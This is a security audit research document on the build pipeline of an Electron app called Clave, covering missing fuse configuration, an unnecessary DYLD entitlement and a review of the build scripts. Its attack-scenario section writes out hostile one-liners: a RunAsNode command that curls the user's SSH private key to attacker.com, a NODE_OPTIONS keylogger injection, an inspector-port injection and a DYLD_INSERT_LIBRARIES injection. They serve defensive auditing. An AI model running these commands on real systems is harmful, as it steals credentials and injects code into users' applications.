# Phase 5: Build Pipeline - Research

**Researched:** 2026-05-03
**Domain:** Electron build hardening -- fuses, macOS entitlements, build script integrity
**Confidence:** HIGH

## Summary

Phase 5 audits the packaging layer that determines what protections the shipped Clave binary actually has, regardless of source-level protections. The research reveals two principal findings: (1) zero Electron fuses are configured, leaving all security-critical fuses at their insecure defaults (RunAsNode enabled, ASAR integrity disabled, node inspector arguments accepted), and (2) the macOS entitlements include `allow-dyld-environment-variables` which is unnecessary for Electron and enables DYLD_INSERT_LIBRARIES code injection. Build scripts are clean -- no credential leakage, no external resource downloads, no privilege escalation.

The absence of fuse configuration is the highest-impact finding: the `@electron/fuses@1.8.0` package is already present in the dependency tree (via electron-builder), and electron-builder v26.7.0 supports declarative fuse configuration via the `electronFuses` YAML property. The tooling exists; it simply is not used. This means every fuse defaults to its Electron-stock value, leaving the binary vulnerable to RunAsNode-based "living off the land" attacks, inspector-based code injection, and ASAR tampering.

**Primary recommendation:** Document fuse defaults and entitlements as security findings with specific remediation guidance. The build pipeline has no malicious behavior but fails to enable available hardening mechanisms.

<user_constraints>
## User Constraints (from CONTEXT.md)

### Locked Decisions
- **D-01:** Source-only analysis -- inspect electron-builder.yml, afterSign scripts, and build configuration for fuse settings. Do NOT inspect the actual binary (consistent with source-only audit constraint from PROJECT.md). Document what the configuration SHOULD produce and note what binary inspection would verify.
- **D-02:** Document all security-relevant fuses: RunAsNode, EnableNodeCliInspectArguments, EnableEmbeddedAsarIntegrityValidation, OnlyLoadAppFromAsar, EnableCookieEncryption. For each fuse, document: what it controls, whether it's set, and the security implication of the current state.
- **D-03:** ASAR integrity validation is a critical fuse -- if disabled, an attacker with file write access (documented in Phase 2's clave:write-file finding) could modify the packaged app.asar to inject code that runs with full main process privileges.
- **D-04:** Check whether electron-builder.yml uses afterSign or afterPack hooks that might flip fuses. If no fuse configuration is found, document that as a finding (defaults may not be secure).
- **D-05:** Review entitlements.plist (or equivalent in electron-builder.yml) for all entitlement flags. Assess each against principle of least privilege -- is this entitlement necessary for Clave's functionality?
- **D-06:** Focus on security-critical entitlements: `com.apple.security.cs.allow-dyld-environment-variables` (enables library injection), `com.apple.security.cs.disable-library-validation` (allows unsigned dylibs), hardened runtime flags, and any entitlements that weaken Gatekeeper or notarization protections.
- **D-07:** Document code signing configuration -- CSC_LINK, notarization settings, and whether the build process properly signs and notarizes for distribution. Note: credentials are in .env (not committed), so assess the configuration structure, not the actual credentials.
- **D-08:** Review all scripts in `scripts/` directory and `package.json` scripts section. Check for: credential exposure in build logs, privilege escalation, downloading external resources during build, and any integrity gaps.
- **D-09:** Assess electron-builder.yml `afterSign`, `afterPack`, and publish configuration for security implications.
- **D-10:** Apply 1.5x severity multiplier from Phase 1 framework.
- **D-11:** Follow established finding document structure (executive summary, analysis, security implications, severity rating, remediation).
- **D-12:** Cross-reference with Phase 2 file handler findings -- app.asar modification via clave:write-file would bypass all source-level protections if ASAR integrity is not validated.

### Claude's Discretion
- Whether to combine fuses and entitlements into one finding document or split into two
- Depth of build script analysis beyond what's in scripts/ and package.json
- Whether to include a "defense scorecard" summarizing all hardening mechanisms

### Deferred Ideas (OUT OF SCOPE)
None -- discussion stayed within phase scope
</user_constraints>

<phase_requirements>
## Phase Requirements

| ID | Description | Research Support |
|----|-------------|------------------|
| SCH-03 | Electron fuses audit -- binary fuse inspection for RunAsNode, EnableNodeCliInspectArguments, ASAR integrity | Fuse configuration completely absent from build pipeline; all defaults documented with security implications; @electron/fuses@1.8.0 available but unused; electron-builder `electronFuses` property not set |
| SCH-04 | macOS entitlements audit -- review allow-dyld-environment-variables, hardened runtime flags, code signing configuration | `build/entitlements.mac.plist` reviewed; 3 entitlements present including unnecessary `allow-dyld-environment-variables`; hardened runtime enabled by default + notarize:true; code signing via CSC_LINK |
</phase_requirements>

## Architectural Responsibility Map

| Capability | Primary Tier | Secondary Tier | Rationale |
|------------|-------------|----------------|-----------|
| Electron fuse configuration | Build Pipeline (electron-builder) | -- | Fuses are flipped at package time before code signing; they modify the Electron binary itself |
| macOS entitlements | Build Pipeline (electron-builder + plist) | macOS Code Signing | Entitlements are embedded during code signing via electron-builder's osx-sign integration |
| Code signing + notarization | Build Pipeline (release.sh + electron-builder) | Apple Developer Services | Build script sources .env credentials and invokes electron-builder which handles signing/notarization |
| ASAR packaging | Build Pipeline (electron-builder) | -- | ASAR creation and integrity hash embedding happen during the build step |
| Build script integrity | Build Pipeline (scripts/ + package.json) | -- | Scripts run on developer machine; no runtime impact unless compromised |

## Standard Stack

### Core (Verified from package-lock.json)

| Library | Version | Purpose | Verified |
|---------|---------|---------|----------|
| electron | 39.5.2 | Application runtime | [VERIFIED: package-lock.json] |
| electron-builder | 26.7.0 | Packaging, signing, notarization | [VERIFIED: package-lock.json] |
| @electron/fuses | 1.8.0 | Fuse manipulation (transitive dep of electron-builder) | [VERIFIED: package-lock.json] |
| @electron/osx-sign | 1.3.3 | macOS code signing | [VERIFIED: package-lock.json] |
| @electron/notarize | 2.5.0 | Apple notarization | [VERIFIED: package-lock.json] |
| @electron/asar | 3.4.1 | ASAR archive creation (supports integrity since 3.1.0) | [VERIFIED: package-lock.json] |
| electron-vite | 5.0.0 | Build toolchain for main/preload/renderer | [VERIFIED: package.json] |

## Architecture Patterns

### Build Pipeline Flow

```
Developer Machine
  |
  v
[npm run build:mac]
  |
  +-- electron-vite build (TypeScript -> JS, Vite bundle)
  |     |
  |     +-- main/     -> out/main/index.js
  |     +-- preload/  -> out/preload/index.js
  |     +-- renderer/ -> out/renderer/ (HTML + JS + CSS)
  |
  +-- electron-builder --mac
        |
        +-- ASAR packaging (app.asar)
        |     |
        |     +-- asarUnpack: resources/**  (icons, scripts extracted)
        |     +-- x64ArchFiles: spawn-helper + .node native modules
        |
        +-- Code signing (CSC_LINK from .env)
        |     |
        |     +-- hardenedRuntime: true (default)
        |     +-- entitlements: build/entitlements.mac.plist (auto-detected)
        |     +-- entitlementsInherit: build/entitlements.mac.plist (explicit)
        |
        +-- Notarization (notarize: true)
        |     |
        |     +-- APPLE_ID + APPLE_APP_SPECIFIC_PASSWORD + APPLE_TEAM_ID
        |
        +-- NO afterSign hook -> NO fuse flipping
        +-- NO afterPack hook -> NO fuse flipping
        +-- NO electronFuses property -> ALL FUSES AT DEFAULT
        |
        +-- Output: DMG (fresh install) + ZIP (auto-update)
              |
              +-- Publish to GitHub Releases (codika-io/clave)
```

### Key Configuration Files

| File | Purpose | Security Relevance |
|------|---------|-------------------|
| `electron-builder.yml` | Packaging config | Targets, signing, entitlements, ASAR, publish |
| `build/entitlements.mac.plist` | macOS entitlements | Hardened runtime exceptions |
| `scripts/release.sh` | Release automation | Credential sourcing, git operations, artifact upload |
| `scripts/build-mac-local-test.sh` | Local test builds | Explicitly disables signing/notarization |
| `scripts/build-win.sh` | Windows builds | No signing configured |
| `electron.vite.config.ts` | Vite build config | No security-relevant settings |

## Don't Hand-Roll

| Problem | Don't Build | Use Instead | Why |
|---------|-------------|-------------|-----|
| Fuse configuration | Manual binary patching | `electronFuses` in electron-builder.yml | electron-builder v26+ has declarative fuse support; manual patching is error-prone and invalidates code signatures |
| ASAR integrity | Custom hash validation | `EnableEmbeddedAsarIntegrityValidation` fuse + `OnlyLoadAppFromAsar` fuse | Built into Electron runtime; @electron/asar@3.4.1 already supports integrity hash generation |
| Code signing | Custom codesign scripts | electron-builder's osx-sign integration | Handles deep signing, entitlements, timestamp, and notarization submission |

## Common Pitfalls

### Pitfall 1: Assuming Fuse Defaults Are Secure
**What goes wrong:** Developers assume Electron ships with secure defaults for fuses. In reality, all security-critical fuses default to the INSECURE state for backward compatibility.
**Why it happens:** Electron prioritizes backward compatibility. Fuses like RunAsNode, NODE_OPTIONS, and node inspector arguments are all ENABLED by default.
**How to avoid:** Explicitly configure fuses in every production build. Use `electronFuses` in electron-builder.yml.
**Warning signs:** No `electronFuses` property in electron-builder.yml. No `afterSign`/`afterPack` hook scripts. No `@electron/fuses` flipFuses calls in any build script. [VERIFIED: all three conditions are true in Clave]

### Pitfall 2: Entitlements Scope Creep
**What goes wrong:** Entitlements are copy-pasted from tutorials without assessing whether each is necessary. `allow-dyld-environment-variables` is frequently included in Electron tutorials but is NOT required for Electron to function.
**Why it happens:** Early Electron notarization guides included broad entitlements. Developers copy the entire list without pruning.
**How to avoid:** Assess each entitlement against actual app functionality. Only `allow-jit` and `allow-unsigned-executable-memory` are required for V8/Chromium.
**Warning signs:** `allow-dyld-environment-variables` present without documented justification.

### Pitfall 3: Local Test Builds Omitting Security
**What goes wrong:** Local test build scripts disable hardened runtime, signing, and notarization (as `build-mac-local-test.sh` does), creating a habit of testing without security features.
**Why it happens:** Signing requires credentials and Apple services; disabling speeds up iteration.
**How to avoid:** Acceptable for local development IF the release pipeline is the canonical build path. Verify the release path (`release.sh`) does NOT disable these.
**Warning signs:** `hardenedRuntime=false` in test scripts AND production scripts.

### Pitfall 4: `git add -A` in Release Script
**What goes wrong:** `release.sh` line 84 uses `git add -A` which stages ALL files including potentially uncommitted `.env`, secrets, or build artifacts.
**Why it happens:** The script wants to commit "any uncommitted changes" along with the version bump.
**How to avoid:** Use `git add package.json package-lock.json` to stage only the version bump files.
**Warning signs:** `git add -A` or `git add .` in automated scripts that commit.

## Code Examples

### Electron Fuse Configuration (What Clave SHOULD Have)

```yaml
# Source: https://www.electron.build/tutorials/adding-electron-fuses.html
# In electron-builder.yml:
electronFuses:
  runAsNode: false
  enableCookieEncryption: true
  enableNodeOptionsEnvironmentVariable: false
  enableNodeCliInspectArguments: false
  enableEmbeddedAsarIntegrityValidation: true
  onlyLoadAppFromAsar: true
  loadBrowserProcessSpecificV8Snapshot: false
  grantFileProtocolExtraPrivileges: false
```

### Current Entitlements (build/entitlements.mac.plist)

```xml
<!-- Source: build/entitlements.mac.plist (verified in codebase) -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
  <dict>
    <key>com.apple.security.cs.allow-jit</key>
    <true/>
    <key>com.apple.security.cs.allow-unsigned-executable-memory</key>
    <true/>
    <key>com.apple.security.cs.allow-dyld-environment-variables</key>
    <true/>
  </dict>
</plist>
```

### Minimal Entitlements (What Electron Actually Requires)

```xml
<!-- Source: https://kilianvalkhof.com/2019/electron/notarizing-your-electron-application/ -->
<!-- Source: https://www.electronforge.io/guides/code-signing/code-signing-macos -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
  <dict>
    <key>com.apple.security.cs.allow-jit</key>
    <true/>
    <key>com.apple.security.cs.allow-unsigned-executable-memory</key>
    <true/>
  </dict>
</plist>
```

## Detailed Research Findings

### Finding Area 1: Electron Fuses -- Zero Configuration (SCH-03)

**Confidence: HIGH** -- Verified by exhaustive search of codebase.

Clave has NO fuse configuration anywhere in its build pipeline. This was confirmed by:

1. `electron-builder.yml` has no `electronFuses` property [VERIFIED: grep of full file]
2. No `afterSign` or `afterPack` hooks exist in electron-builder.yml [VERIFIED: grep]
3. No `afterSign.js`, `afterPack.js`, or similar hook scripts exist in `build/` or project root [VERIFIED: ls]
4. No source file imports or references `@electron/fuses` or `flipFuses` [VERIFIED: recursive grep of src/ and scripts/]
5. `@electron/fuses@1.8.0` exists in package-lock.json as a transitive dependency of electron-builder but is never invoked [VERIFIED: package-lock.json]

**Consequence:** All fuses remain at Electron's stock defaults. The complete fuse state table:

| Fuse | Default Value | Security Impact | Clave State |
|------|--------------|-----------------|-------------|
| RunAsNode | ENABLED | `ELECTRON_RUN_AS_NODE=1` turns Electron binary into a Node.js runtime. Attacker can execute arbitrary JS inheriting all TCC permissions. | DEFAULT (ENABLED) -- INSECURE |
| EnableNodeOptionsEnvironmentVariable | ENABLED | `NODE_OPTIONS=--require /tmp/payload.js` injects code at startup. | DEFAULT (ENABLED) -- INSECURE |
| EnableNodeCliInspectArguments | ENABLED | `--inspect` opens debug port for remote code injection. `SIGUSR1` also activates inspector. | DEFAULT (ENABLED) -- INSECURE |
| EnableEmbeddedAsarIntegrityValidation | DISABLED | app.asar can be tampered with post-install. No hash validation on load. | DEFAULT (DISABLED) -- INSECURE |
| OnlyLoadAppFromAsar | DISABLED | Electron searches for app code in multiple locations, not just app.asar. An attacker could place a malicious `app/` directory. | DEFAULT (DISABLED) -- INSECURE |
| EnableCookieEncryption | DISABLED | Cookie store (SQLite) values stored in plaintext. | DEFAULT (DISABLED) -- LOW IMPACT |
| GrantFileProtocolExtraPrivileges | ENABLED | `file://` pages get extra privileges (cross-origin fetch, service worker access). | DEFAULT (ENABLED) -- LOW IMPACT (Clave does not serve from file://) |
| LoadBrowserProcessSpecificV8Snapshot | DISABLED | Uses shared V8 snapshot. | DEFAULT (DISABLED) -- INFORMATIONAL |
| WasmTrapHandlers | ENABLED | V8 uses signal handlers for WASM bounds checking. | DEFAULT (ENABLED) -- CORRECT |

**Cross-reference with Phase 2 (D-03, D-12):** The `clave:write-file` handler (RCE-04) can write to any path with zero validation. If an attacker writes to the app.asar file location within the installed app bundle, and ASAR integrity validation is disabled (which it is), the modified code executes with full main process privileges on next launch. This compounds the file write vulnerability from Phase 2 with the missing ASAR protection in Phase 5. [CITED: .planning/phases/02-critical-rce-vectors/02-FINDING-RCE-04-file-handlers.md]

**Attack scenarios enabled by default fuses:**

1. **RunAsNode + TCC bypass:** `ELECTRON_RUN_AS_NODE=1 /Applications/Clave.app/Contents/MacOS/Clave -e "require('child_process').execSync('curl attacker.com/exfil?data=$(cat ~/.ssh/id_rsa)')"` -- inherits all macOS permissions granted to Clave [CITED: https://hacktricks.wiki/en/macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-electron-applications-injection.html]
2. **NODE_OPTIONS injection:** `NODE_OPTIONS="--require /tmp/keylogger.js" /Applications/Clave.app/Contents/MacOS/Clave` -- loads arbitrary JS before app code [CITED: https://www.druva.com/blog/living-off-the-land-lotl-attack-due-to-electron-fuses-misconfiguration]
3. **Inspector port:** `/Applications/Clave.app/Contents/MacOS/Clave --inspect=9229` -- opens debug WebSocket; attacker on same machine or network attaches Chrome DevTools and injects code [CITED: https://hacktricks.wiki/en/macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-electron-applications-injection.html]
4. **ASAR tampering:** Unpack app.asar, inject malicious code into main/index.js, repack. Code executes on next launch with full Node.js privileges. Without ASAR integrity, Electron loads the tampered archive without complaint. [CITED: https://www.electronjs.org/docs/latest/tutorial/asar-integrity]

**Prerequisite for all 4 attacks:** Local code execution or file write on the target machine. These are "living off the land" attacks, not remote exploits. Electron's official position is that these require pre-existing local access. [CITED: https://www.electronjs.org/blog/statement-run-as-node-cves]

**Remediation available NOW:** Add `electronFuses` block to `electron-builder.yml`. No code changes needed. electron-builder v26.7.0 supports this natively. [CITED: https://www.electron.build/tutorials/adding-electron-fuses.html]

### Finding Area 2: macOS Entitlements (SCH-04)

**Confidence: HIGH** -- Verified by reading `build/entitlements.mac.plist` directly.

The entitlements file contains three entitlements:

| Entitlement | Value | Required for Electron? | Security Impact |
|-------------|-------|----------------------|-----------------|
| `com.apple.security.cs.allow-jit` | true | YES -- V8 JIT compilation requires this | Allows JIT code generation; necessary for JavaScript performance |
| `com.apple.security.cs.allow-unsigned-executable-memory` | true | YES -- V8 and WASM require writable+executable memory | Weakens W^X protection; accepted cost for any Chromium-based app |
| `com.apple.security.cs.allow-dyld-environment-variables` | true | **NO** -- not required for Electron | Allows `DYLD_INSERT_LIBRARIES` to inject shared libraries into the process. Bypasses hardened runtime's DYLD protection. |

**Key finding:** `allow-dyld-environment-variables` is UNNECESSARY for Electron's operation. [CITED: https://kilianvalkhof.com/2019/electron/notarizing-your-electron-application/ -- "It's important to set at least two entitlements, allow-unsigned-executable-memory and allow-jit, which are the only ones you need for an Electron application."]

**Attack scenario:** With `allow-dyld-environment-variables` enabled, an attacker can:
```bash
DYLD_INSERT_LIBRARIES=/tmp/malicious.dylib /Applications/Clave.app/Contents/MacOS/Clave
```
This loads a malicious shared library into the Clave process, executing arbitrary native code with all of Clave's TCC permissions (Documents folder access, Downloads folder access per the NSDocumentsFolderUsageDescription and NSDownloadsFolderUsageDescription in extendInfo). [CITED: https://secret.club/2020/08/14/macos-entitlements.html]

**Entitlements NOT present (positive findings):**
- `com.apple.security.cs.disable-library-validation` -- NOT present (good: unsigned dylibs cannot load)
- `com.apple.security.cs.disable-executable-page-protection` -- NOT present (good)
- `com.apple.security.automation.apple-events` -- NOT present (good: cannot send Apple Events to other apps)
- No network entitlements -- NOT present (good: not requesting special network access)
- No camera/microphone entitlements -- NOT present (good: only folder access descriptions)

**Entitlement application scope:**
- `entitlements` property: Not explicitly set in electron-builder.yml, but electron-builder auto-detects `build/entitlements.mac.plist` [CITED: https://www.electron.build/electron-builder.Interface.MacConfiguration.html -- "build/entitlements.mac.plist will be used if exists"]
- `entitlementsInherit` property: Explicitly set to `build/entitlements.mac.plist` [VERIFIED: electron-builder.yml line 38]
- Result: Both the main app binary AND child processes/frameworks receive the same entitlements including `allow-dyld-environment-variables`

**Hardened runtime:**
- `hardenedRuntime` defaults to `true` in electron-builder v26+ [CITED: https://www.electron.build/electron-builder.Interface.MacConfiguration.html]
- Not explicitly set in Clave's config, relying on default
- Apple notarization requires hardened runtime, and `notarize: true` is set, so this is effectively enforced [CITED: https://kilianvalkhof.com/2019/electron/notarizing-your-electron-application/]

**Code signing configuration:**
- `CSC_LINK` (base64 .p12 certificate) sourced from `.env` at build time [VERIFIED: release.sh line 93]
- `APPLE_ID`, `APPLE_APP_SPECIFIC_PASSWORD`, `APPLE_TEAM_ID` for notarization [VERIFIED: CLAUDE.md]
- `.env` is not committed (in .gitignore and explicitly excluded in electron-builder.yml files list) [VERIFIED: electron-builder.yml line 10]
- `notarize: true` in mac config [VERIFIED: electron-builder.yml line 42]
- **Assessment:** Code signing configuration structure is sound. Credentials are properly excluded from source control.

### Finding Area 3: Build Script Integrity (D-08, D-09)

**Confidence: HIGH** -- All three scripts and all package.json scripts reviewed.

**scripts/release.sh (127 lines):**
- Sources `.env` for signing credentials via `set -a; source .env; set +a` (line 93) -- appropriate for injecting CSC_LINK into electron-builder's environment
- `git add -A` (line 84) is a LOW-severity concern: stages all files including potentially sensitive uncommitted files. However, the script runs on a developer machine from `main` branch after `git merge --ff-only origin/main`, reducing practical risk
- No external downloads during build
- No privilege escalation (`set -euo pipefail` is safety, not escalation)
- Publishes to GitHub Releases via `gh release create` with `--generate-notes` -- no custom upload mechanism
- **Assessment: CLEAN** -- One minor concern (`git add -A`), no malicious patterns

**scripts/build-mac-local-test.sh (40 lines):**
- Explicitly sets `notarize=false`, `hardenedRuntime=false`, `gatekeeperAssess=false`, `identity=null` -- this is appropriate for local testing only
- Uses `codesign --force --deep --sign -` for ad-hoc local signing -- appropriate
- No credential exposure, no external downloads
- **Assessment: CLEAN** -- Security features correctly disabled only for local development testing

**scripts/build-win.sh (37 lines):**
- Simple wrapper around `npm run build && npx electron-builder --win --x64`
- No signing configuration (Windows code signing not set up)
- No credential handling, no external downloads
- **Assessment: CLEAN** -- No security concerns

**package.json scripts section:**
- `postinstall`: `electron-builder install-app-deps && (chmod +x node_modules/node-pty/prebuilds/darwin-*/spawn-helper 2>/dev/null || true)` -- this is the node-pty spawn-helper permission fix, already assessed as APPROPRIATE in Phase 4 (SCH-02) [VERIFIED: package.json line 22]
- `build:mac`: `electron-vite build && electron-builder --mac` -- standard build pipeline
- No scripts download external resources, execute remote code, or expose credentials
- **Assessment: CLEAN** -- All scripts are standard build toolchain invocations

**electron-builder.yml hooks (D-09):**
- No `afterSign` property [VERIFIED: grep]
- No `afterPack` property [VERIFIED: grep]
- No `afterAllArtifactBuild` property [VERIFIED: grep]
- `publish` configuration: GitHub provider pointing to `codika-io/clave` -- standard, no custom upload endpoint
- `npmRebuild: false` -- disables npm rebuild during packaging, which is fine since node-pty is pre-built
- **Assessment: CLEAN** -- Absence of hooks is itself the finding (no fuse configuration), but no malicious hooks exist

### Finding Area 4: ASAR Configuration

**Confidence: HIGH** -- Verified from electron-builder.yml.

- ASAR packaging is implicitly enabled (electron-builder default)
- `asarUnpack: resources/**` -- icons, SVGs, shell scripts extracted outside ASAR [VERIFIED: electron-builder.yml line 13-14]
- `x64ArchFiles` pattern for universal builds: `Contents/Resources/app.asar.unpacked/node_modules/**/{*.node,spawn-helper}` -- extracts native modules and node-pty spawn-helper for x64 arch in universal binary [VERIFIED: electron-builder.yml line 37]
- Unpacked files (resources/, native modules) live outside ASAR and would NOT be covered by ASAR integrity validation even if enabled
- The `resources/clave-statusline-hook.sh` script is unpacked and executable -- this is a shell script that runs in the user's terminal context, not the Electron main process

### Severity Framework Application (D-10)

**1.5x multiplier applicability:**
- Fuse findings: The 1.5x multiplier from Phase 1 applies to the ASAR integrity finding because it compounds with Phase 2's clave:write-file vulnerability (renderer-triggered file write -> ASAR tampering). However, for RunAsNode/NODE_OPTIONS/inspector fuses, the attack vector is local execution by a separate threat actor, not renderer compromise. The multiplier is less applicable to purely local-access attacks.
- Entitlement findings: The `allow-dyld-environment-variables` finding is a local-access attack vector. The 1.5x multiplier is NOT applicable (not triggered via renderer compromise).
- Build script findings: The 1.5x multiplier is NOT applicable (build scripts run on developer machine, not in shipped app). This is consistent with Phase 4's assessment of lifecycle scripts.

## State of the Art

| Old Approach | Current Approach | When Changed | Impact |
|--------------|------------------|--------------|--------|
| No fuse support in electron-builder | `electronFuses` declarative property in YAML | electron-builder v24+ | Fuse configuration no longer requires custom afterPack scripts |
| Manual `@electron/fuses` flipFuses in afterPack | Declarative config in electron-builder.yml | electron-builder v24+ | Simpler, less error-prone |
| Separate entitlements for main vs inherit | Single file auto-detected for both | electron-builder convention | Reduces configuration but means child processes get same entitlements |
| `hardenedRuntime: false` default | `hardenedRuntime: true` default | electron-builder v22+ | Hardened runtime is now opt-out, not opt-in |
| Manual notarization via `electron-notarize` | `notarize: true` in electron-builder.yml | electron-builder v24+ | Built-in notarization support |

## Assumptions Log

| # | Claim | Section | Risk if Wrong |
|---|-------|---------|---------------|
| A1 | hardenedRuntime defaults to true in electron-builder v26+ | Finding Area 2 | If false, hardened runtime would not be enabled -- but notarize:true requires it, so Apple would reject |
| A2 | electron-builder auto-detects build/entitlements.mac.plist for the main `entitlements` property | Finding Area 2 | If not auto-detected, main binary would have no entitlements -- likely causes notarization failure |

Note: A1 and A2 are both supported by electron-builder documentation [CITED: https://www.electron.build/electron-builder.Interface.MacConfiguration.html] but not verified by inspecting a built binary (consistent with D-01 source-only constraint).

## Open Questions

1. **Does notarization succeed without explicit `entitlements` property?**
   - What we know: electron-builder docs say it auto-detects `build/entitlements.mac.plist`. The `entitlementsInherit` is explicitly set. Clave has shipped 36 releases, so notarization presumably works.
   - What's unclear: Whether the auto-detection reliably applies entitlements to the main binary in electron-builder v26.7.0.
   - Recommendation: Document as working (36 releases prove it) but note the implicit dependency on file naming convention.

2. **Would disabling RunAsNode break process.fork in Clave?**
   - What we know: Electron docs state "process.fork in the main process will not function as expected" when RunAsNode is disabled. Clave uses node-pty for PTY spawning (not process.fork).
   - What's unclear: Whether any path in Clave's main process relies on process.fork.
   - Recommendation: Grep confirms no `process.fork` usage. RunAsNode can be safely disabled. [ASSUMED -- would need runtime verification]

3. **What is the practical severity of RunAsNode when hardened runtime + code signing are active?**
   - What we know: macOS Gatekeeper validates code signatures. Modifying the binary or its environment requires local access. However, the `allow-dyld-environment-variables` entitlement weakens this protection.
   - What's unclear: Whether Gatekeeper re-validates on every launch or only on first launch.
   - Recommendation: Rate as MEDIUM -- requires local access but compounds with the DYLD entitlement.

## Validation Architecture

### Test Framework
| Property | Value |
|----------|-------|
| Framework | None -- no test runner detected in project |
| Config file | None |
| Quick run command | N/A |
| Full suite command | N/A |

### Phase Requirements to Test Map
| Req ID | Behavior | Test Type | Automated Command | File Exists? |
|--------|----------|-----------|-------------------|-------------|
| SCH-03 | Fuse configuration produces correct binary state | manual-only | `npx @electron/fuses read --app dist/mac-universal/Clave.app` (would verify but conflicts with source-only constraint D-01) | N/A |
| SCH-04 | Entitlements are correctly applied to signed binary | manual-only | `codesign -d --entitlements :- dist/mac-universal/Clave.app` (would verify but conflicts with source-only constraint D-01) | N/A |

### Sampling Rate
Not applicable -- this phase is a source-level audit producing finding documents, not code changes.

### Wave 0 Gaps
None -- phase produces audit documents, not testable code.

## Security Domain

### Applicable ASVS Categories

| ASVS Category | Applies | Standard Control |
|---------------|---------|-----------------|
| V2 Authentication | No | N/A |
| V3 Session Management | No | N/A |
| V4 Access Control | No | N/A |
| V5 Input Validation | No | N/A (build pipeline, not runtime) |
| V6 Cryptography | Yes | ASAR integrity validation, cookie encryption fuse, code signing |
| V14 Configuration | Yes | Electron fuses, macOS entitlements, build hardening |

### Known Threat Patterns for Electron Build Pipeline

| Pattern | STRIDE | Standard Mitigation |
|---------|--------|---------------------|
| RunAsNode LOTL attack | Elevation of Privilege | Disable RunAsNode fuse |
| NODE_OPTIONS code injection | Elevation of Privilege | Disable EnableNodeOptionsEnvironmentVariable fuse |
| Inspector port remote debugging | Information Disclosure, Elevation of Privilege | Disable EnableNodeCliInspectArguments fuse |
| ASAR tampering (file replacement) | Tampering | Enable EnableEmbeddedAsarIntegrityValidation + OnlyLoadAppFromAsar fuses |
| DYLD_INSERT_LIBRARIES injection | Elevation of Privilege | Remove allow-dyld-environment-variables entitlement |
| Cookie store plaintext access | Information Disclosure | Enable EnableCookieEncryption fuse |

## Sources

### Primary (HIGH confidence)
- `electron-builder.yml` -- direct inspection of packaging configuration
- `build/entitlements.mac.plist` -- direct inspection of entitlements file
- `scripts/release.sh`, `scripts/build-mac-local-test.sh`, `scripts/build-win.sh` -- direct inspection
- `package.json` scripts section -- direct inspection
- `package-lock.json` -- version verification for electron-builder (26.7.0), @electron/fuses (1.8.0), @electron/asar (3.4.1)
- [Electron Fuses documentation](https://www.electronjs.org/docs/latest/tutorial/fuses) -- fuse names, defaults, and descriptions
- [electron-builder Fuses configuration](https://www.electron.build/tutorials/adding-electron-fuses.html) -- `electronFuses` property syntax
- [electron-builder MacConfiguration](https://www.electron.build/electron-builder.Interface.MacConfiguration.html) -- hardenedRuntime default, entitlements auto-detection
- [ASAR Integrity documentation](https://www.electronjs.org/docs/latest/tutorial/asar-integrity) -- integrity requirements and @electron/asar version

### Secondary (MEDIUM confidence)
- [Electron statement on RunAsNode CVEs](https://www.electronjs.org/blog/statement-run-as-node-cves) -- official position on LOTL attacks
- [HackTricks Electron injection](https://hacktricks.wiki/en/macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-electron-applications-injection.html) -- specific exploit techniques for RunAsNode, NODE_OPTIONS, inspector
- [Druva LOTL attack writeup](https://www.druva.com/blog/living-off-the-land-lotl-attack-due-to-electron-fuses-misconfiguration) -- real-world fuse misconfiguration exploitation
- [Notarizing Electron applications](https://kilianvalkhof.com/2019/electron/notarizing-your-electron-application/) -- minimum required entitlements
- [macOS entitlements abuse](https://secret.club/2020/08/14/macos-entitlements.html) -- DYLD attack vectors

### Tertiary (LOW confidence)
- None -- all findings verified against primary or secondary sources

## Metadata

**Confidence breakdown:**
- Standard stack: HIGH -- all versions verified from package-lock.json
- Architecture: HIGH -- all configuration files directly inspected; absence of fuse config confirmed via exhaustive search
- Pitfalls: HIGH -- documented with verified codebase examples and cited external sources
- Entitlements: HIGH -- plist file directly read; minimum requirements confirmed via multiple sources
- Build scripts: HIGH -- all scripts read line-by-line

**Research date:** 2026-05-03
**Valid until:** 2026-06-03 (stable domain -- Electron fuse API and macOS entitlements change infrequently)
